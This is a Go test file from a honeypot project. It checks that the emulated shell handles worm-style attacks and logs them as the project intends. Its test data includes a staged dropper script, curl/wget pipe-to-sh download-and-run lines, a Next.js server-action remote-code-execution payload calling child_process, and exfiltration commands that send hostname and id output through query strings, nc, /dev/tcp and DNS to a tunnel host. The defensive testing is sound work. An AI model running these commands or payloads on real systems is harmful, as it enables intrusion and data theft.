package fetch

import (
	"bytes"
	"context"
	"crypto/tls"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"strings"
	"sync"
	"testing"
	"time"

	_ "github.com/the-it-dept/honeypot/internal/cmds/core" // what the script runs
	"github.com/the-it-dept/honeypot/internal/cmds/sys"
	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/identity"
	"github.com/the-it-dept/honeypot/internal/loot"
	"github.com/the-it-dept/honeypot/internal/services/web"
	"github.com/the-it-dept/honeypot/internal/shell"
	"github.com/the-it-dept/honeypot/internal/svc"
	"github.com/the-it-dept/honeypot/internal/testkit"
	"github.com/the-it-dept/honeypot/internal/vfs"
	"github.com/the-it-dept/honeypot/internal/world"
)

const (
	tunnel  = "two-random-words.trycloudflare.com"
	plainly = "files.example.com" // one that nobody here plays
)

// den is a server of the test's that stands behind a public name, with the rules as they are in the product: only the
// wire of the connection leads to it.
type den struct {
	f   *Fetcher
	d   svc.Deps
	mem *event.Memory
	end func() // of the log: then all that happened is in it

	mu    sync.Mutex
	asked []string
}

func (n *den) requests() string { n.mu.Lock(); defer n.mu.Unlock(); return strings.Join(n.asked, " ") }

func newDen(t *testing.T, seed string, h http.HandlerFunc) *den {
	t.Helper()
	n := &den{}
	s := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, q *http.Request) {
		n.mu.Lock()
		n.asked = append(n.asked, q.Method+" "+q.Host+q.URL.String())
		n.mu.Unlock()
		h(w, q)
	}))
	t.Cleanup(s.Close)
	d, mem, stop := testkit.Deps()
	t.Cleanup(stop)
	if seed != "" {
		d.Machine = identity.New(identity.Seed(seed), "b300", netip.MustParseAddr("203.0.113.10"), testkit.Now.Add(-48*time.Hour))
		d.Homes = vfs.NewHomes(world.Build(d.Machine, testkit.Now), 16)
	}
	m := d.Machine
	n.f = New(Options{Never: sys.NeverAsked, Bait: func(s string) bool { return loot.Hides(m, s) }, Tells: func(src netip.Addr, u *url.URL) bool { return loot.Tells(m, d.Zones, src, u) }})
	n.f.resolve = func(_ context.Context, host string) ([]netip.Addr, error) {
		if host != tunnel && host != plainly {
			return nil, errors.New("no such host")
		}
		return []netip.Addr{netip.MustParseAddr("104.16.230.132")}, nil
	}
	n.f.roots = func(x *http.Transport) {
		x.TLSClientConfig = &tls.Config{InsecureSkipVerify: true} //nolint:gosec // the test's own server
		x.DialContext = func(ctx context.Context, _, at string) (net.Conn, error) {
			if at != tunnel+":443" && at != plainly+":443" {
				return nil, fmt.Errorf("the test has no %s", at)
			}
			return (&net.Dialer{}).DialContext(ctx, "tcp", s.Listener.Addr().String())
		}
	}
	d.Fetch = n.f
	n.d, n.mem, n.end = d, mem, stop
	return n
}

func (n *den) of(kind event.Kind) (l []event.Event) {
	n.end()
	for _, e := range n.mem.Events() {
		if e.Kind == kind {
			l = append(l, e)
		}
	}
	return l
}

// boot is a script like those that come this way: it looks round, gets a second thing with the same token, and leaves
// something behind.
const boot = `#!/bin/sh
D=$(mktemp -d /tmp/.nXXXXXX) || D=/tmp
A=$(uname -m)
[ -n "$LIGHT" ] && echo light > $D/mode
get() { curl -fsSL -m 45 "$1" -o "$2" 2>/dev/null || wget -qO "$2" "$1" 2>/dev/null; }
get "https://` + tunnel + `/get/missing.$A?k=` + token + `" $D/a || get "https://` + tunnel + `/get/agent.x86_64?k=` + token + `" $D/a
chmod +x $D/a
echo "stage two is $(wc -c < $D/a) bytes" > /tmp/.done
`

func payload(w http.ResponseWriter, q *http.Request) {
	switch {
	case q.URL.Query().Get("k") != token:
		http.NotFound(w, q)
	case q.URL.Path == "/get/first_step.sh":
		_, _ = io.WriteString(w, boot)
	case q.URL.Path == "/get/agent.x86_64":
		_, _ = w.Write([]byte("\x7fELF not really"))
	default:
		http.NotFound(w, q)
	}
}

func (n *den) line(t *testing.T, s string) (string, int) {
	t.Helper()
	ctx, cancel := context.WithTimeout(t.Context(), 40*time.Second)
	defer cancel()
	var out bytes.Buffer
	st := shell.New(shell.Options{Deps: n.d, Sess: svc.NewSession(n.d.Bus, "ssh", netip.AddrPortFrom(src, 40000), 22), User: "root", Stdin: strings.NewReader(""), Stdout: &out, Stderr: &out}).Run(ctx, s)
	return out.String(), st
}

// A worm that has its script behind an address with a token gets it, as it does everywhere, and the script runs.
func TestAWormComesForItsScript(t *testing.T) {
	const at = "https://" + tunnel + "/get/first_step.sh?k=" + token
	for name, line := range map[string]string{
		"curl to sh":      `(curl -fsS -m 45 "` + at + `" || wget -qO- "` + at + `") | LIGHT=1 sh >/dev/null 2>&1`,
		"wget to sh":      `(wget -qO- "` + at + `" || curl -fsSL "` + at + `") | LIGHT=1 bash`,
		"curl to a file":  `cd /tmp && curl -fsSLO "` + at + `" && LIGHT=1 sh first_step.sh`,
		"wget to a file":  `cd /tmp && wget -q "` + at + `" && LIGHT=1 sh "first_step.sh?k=` + token + `"`,
		"wget -O":         `wget -q -O /tmp/x.sh "` + at + `"; chmod 755 /tmp/x.sh; LIGHT=1 /tmp/x.sh`,
		"python":          `python3 -c 'import urllib.request as u; open("/tmp/x.sh","wb").write(u.urlopen("` + at + `").read())'; LIGHT=1 sh /tmp/x.sh`,
		"openssl by hand": `printf 'GET /get/first_step.sh?k=` + token + ` HTTP/1.0\r\nHost: ` + tunnel + `\r\n\r\n' | openssl s_client -quiet -connect ` + tunnel + `:443 2>/dev/null | sed '1,/^.$/d' > /tmp/x.sh; LIGHT=1 sh /tmp/x.sh`,
	} {
		t.Run(name, func(t *testing.T) {
			n := newDen(t, "", payload)
			out, _ := n.line(t, line)
			if s, _ := n.line(t, "cat /tmp/.done /tmp/.n*/mode"); s != "stage two is 15 bytes\nlight\n" {
				t.Errorf("it did not run to its end: %q, and it said %q; asked for: %s", s, out, n.requests())
			}
			if s := n.requests(); strings.Count(s, "GET ") != 3 || !strings.HasPrefix(s, "GET "+tunnel+"/get/first_step.sh?k="+token) {
				t.Errorf("asked for: %s", s)
			}
			if l := append(n.of(event.LootSent), n.of(event.CheckIn)...); len(l) > 0 {
				t.Errorf("a download is taken for something that was sent: %v", l)
			}
			got := map[string]string{}
			for _, e := range n.of(event.Download) {
				if len(e.SHA256) == 64 {
					got[strings.TrimPrefix(e.URL, "https://"+tunnel)] = fmt.Sprint(e.Data["outcome"])
				}
			}
			if len(got) != 2 || got["/get/first_step.sh?k="+token] != "fetched" || got["/get/agent.x86_64?k="+token] != "fetched" {
				t.Errorf("in the log: %v", got)
			}
		})
	}
}

// The same through the hole that they come by.
func TestAWormComesThroughTheWeb(t *testing.T) {
	seed := ""
	for i := range 400 {
		s := fmt.Sprint("worm test ", i)
		if identity.New(identity.Seed(s), "b300", netip.MustParseAddr("203.0.113.10"), testkit.Now).Story.HasOn("nextjs", 80) {
			seed = s
			break
		}
	}
	n := newDen(t, seed, payload)
	const at = "https://" + tunnel + "/get/first_step.sh?k=" + token
	js, _ := json.Marshal(`process.mainModule.require('child_process').execSync('(curl -fsS -m 45 "` + at + `" || wget -qO- "` + at + `") | LIGHT=1 sh >/dev/null 2>&1')`)
	body := "--x\r\nContent-Disposition: form-data; name=\"0\"\r\n\r\n{\"then\":\"$1:__proto__:then\",\"status\":\"resolved_model\",\"_response\":{\"_prefix\":" + string(js) + ",\"_formData\":{\"get\":\"$1:constructor:constructor\"}}}\r\n--x\r\nContent-Disposition: form-data; name=\"1\"\r\n\r\n\"$@0\"\r\n--x--\r\n"
	c, server := net.Pipe()
	_ = c.SetDeadline(time.Now().Add(time.Minute))
	sess := svc.NewSession(n.d.Bus, "http", netip.AddrPortFrom(src, 40000), 80)
	go func() {
		defer func() { _ = server.Close() }()
		web.New(n.d, false).Serve(context.Background(), svc.NewConn(server, sess, svc.DefaultLimits))
	}()
	go func() {
		_, _ = fmt.Fprintf(c, "POST / HTTP/1.1\r\nHost: gpu.example.test\r\nNext-Action: x\r\nContent-Type: multipart/form-data; boundary=x\r\nContent-Length: %d\r\nConnection: close\r\n\r\n%s", len(body), body)
	}()
	_, _ = io.ReadAll(c)
	if s := n.requests(); !strings.Contains(s, "first_step.sh") || !strings.Contains(s, "agent.x86_64") {
		t.Errorf("asked for: %s", s)
	}
	if s, _ := n.line(t, "cat /tmp/.done; stat -c %U /tmp/.done"); s != "stage two is 15 bytes\nwww-data\n" {
		t.Errorf("%q", s)
	}
	ran := false
	for _, e := range n.of(event.Command) {
		ran = ran || strings.HasPrefix(e.Command, "get ") || strings.Contains(e.Command, "agent.x86_64")
	}
	if len(n.of(event.LootSent)) > 0 || !ran && len(n.of("script.run")) == 0 && len(n.of("shell.script")) == 0 {
		t.Errorf("in the log: %v", n.mem.Events())
	}
}

// What a script does that does not get it is what it does on any machine: the clients say no in their own way, one after
// the other, and leave what they leave.
func TestAWormWithoutItsScript(t *testing.T) {
	const at = "https://" + tunnel + "/get/first_step.sh?k="
	gone := func(w http.ResponseWriter, q *http.Request) { http.NotFound(w, q) }
	for _, c := range []struct{ name, line, want string }{
		{"both, one after the other", `(curl -fsS -m 45 "` + at + token + `" || wget -qO- "` + at + token + `") | sh; echo "${PIPESTATUS[0]} $?"`, "curl: (22) The requested URL returned error: 404\n8 0\n"},
		{"curl leaves no file", `cd /tmp; curl -fsSL -o b.sh "` + at + token + `"; echo $?; ls b.sh`, "curl: (22) The requested URL returned error: 404\n22\nls: cannot access 'b.sh': No such file or directory\n"},
		{"wget leaves an empty one", `cd /tmp; wget -q -O b.sh "` + at + token + `"; echo $?; stat -c %s b.sh; sh b.sh; echo $?`, "8\n0\n0\n"},
		{"the third way", `curl -fsSL "` + at + token + `" -o /tmp/b.sh 2>/dev/null || wget -q "` + at + token + `" -O /tmp/b.sh || python3 -c 'import urllib.request as u; u.urlopen("` + at + token + `")' 2>&1 | tail -1`, "urllib.error.HTTPError: HTTP Error 404: Not Found\n"},
		// One that is not fetched, since it might do something: the tunnel seems to have nobody behind it.
		{"refused", `(curl -fsS "` + at + `1&run=now" || wget -qO- "` + at + `1&run=now") | sh; echo "${PIPESTATUS[0]}"`, "curl: (22) The requested URL returned error: 530\n8\n"},
	} {
		n := newDen(t, "", gone)
		if s, _ := n.line(t, c.line); s != c.want {
			t.Errorf("%s:\n got %q\nwant %q", c.name, s, c.want)
		}
		if l := n.of(event.LootSent); len(l) > 0 {
			t.Errorf("%s: %v", c.name, l)
		}
		if s := n.requests(); strings.Contains(s, "run=now") || strings.Count(s, "GET ") > 1 {
			t.Errorf("%s: asked for %s", c.name, s)
		}
	}
}

// What a visitor's command would tell somebody is not asked for, whatever it is asked with, and is loot.
func TestNothingIsTold(t *testing.T) {
	for _, line := range []string{
		`curl -s "https://` + tunnel + `/a.sh?k=$(hostname | base64)"`, `wget -qO- "https://` + tunnel + `/$(id | base64 -w0 | tr / _)"`, `curl -s "https://` + tunnel + `/a.sh?u=$(whoami)"`,
		`python3 -c 'import urllib.request as u,socket; u.urlopen("https://` + tunnel + `/a.sh?h="+socket.gethostname())'`, `curl -s -X POST "https://` + tunnel + `/a.sh?k=` + token + `" -d "$(id)"`,
		`printf 'GET /a?u=root HTTP/1.0\r\nHost: ` + tunnel + `\r\n\r\n' | nc -w 2 ` + tunnel + ` 80`, `exec 3<>/dev/tcp/` + tunnel + `/80; printf 'GET /'$(hostname)' HTTP/1.0\r\nHost: ` + tunnel + `\r\n\r\n' >&3; cat <&3`,
		`curl -s "http://$(id | base64 -w0 | cut -c1-60).x.example.com/"`, `dig +short $(hostname).x.example.com`, `curl -s -X GET -d a=b https://` + tunnel + `/get/first_step.sh?k=` + token,
		`curl -s -A "$(id)" https://` + tunnel + `/get/other.sh`,
	} {
		n := newDen(t, "", payload)
		_, _ = n.line(t, line)
		if l := n.of(event.LootSent); len(l) != 1 || l[0].SHA256 == "" && l[0].Data["text"] == nil {
			t.Errorf("%s: %v", line, l)
		}
		if s := n.requests(); s != "" && s != "GET "+tunnel+"/get/other.sh" { // the last: its head stays here
			t.Errorf("%s: it went out: %s", line, s)
		}
	}
	// A server that something came from takes what it is brought. What is brought with a GET is not turned into a download.
	n := newDen(t, "", payload)
	for _, line := range []string{`curl -s https://` + plainly + `/get/other.sh`, `curl -s -X GET -H 'Authorization: Bearer abc' -d '{"a":1}' "https://` + plainly + `/get/first_step.sh?k=` + token + `"`,
		`curl -s -X GET -H 'Transfer-Encoding: chunked' -H 'Authorization: Bearer abc' -d '{"a":1}' "https://` + plainly + `/get/first_step.sh?k=` + token + `"`} {
		_, _ = n.line(t, line)
	}
	if s := n.requests(); s != "GET "+plainly+"/get/other.sh" {
		t.Errorf("asked for: %s", s)
	}
	n = newDen(t, "", payload)
	for _, line := range []string{`curl -s http://abc.interact.sh/`, `curl -s "http://192.0.2.50/ping?ok=1"`, `curl -s -X POST "https://` + tunnel + `/get/first_step.sh?k=` + token + `"`, `nslookup example.com`, `curl -s https://` + tunnel + `/`} {
		_, _ = n.line(t, line)
	}
	if s := n.requests(); s != "GET "+tunnel+"/" {
		t.Errorf("asked for: %s", s)
	}
	if l := n.of(event.LootSent); len(l) > 0 {
		t.Errorf("nothing was brought: %v", l)
	}
	if l := n.of(event.CheckIn); len(l) != 1 || l[0].Host != "abc.interact.sh" {
		t.Errorf("check-ins: %v", l)
	}
}
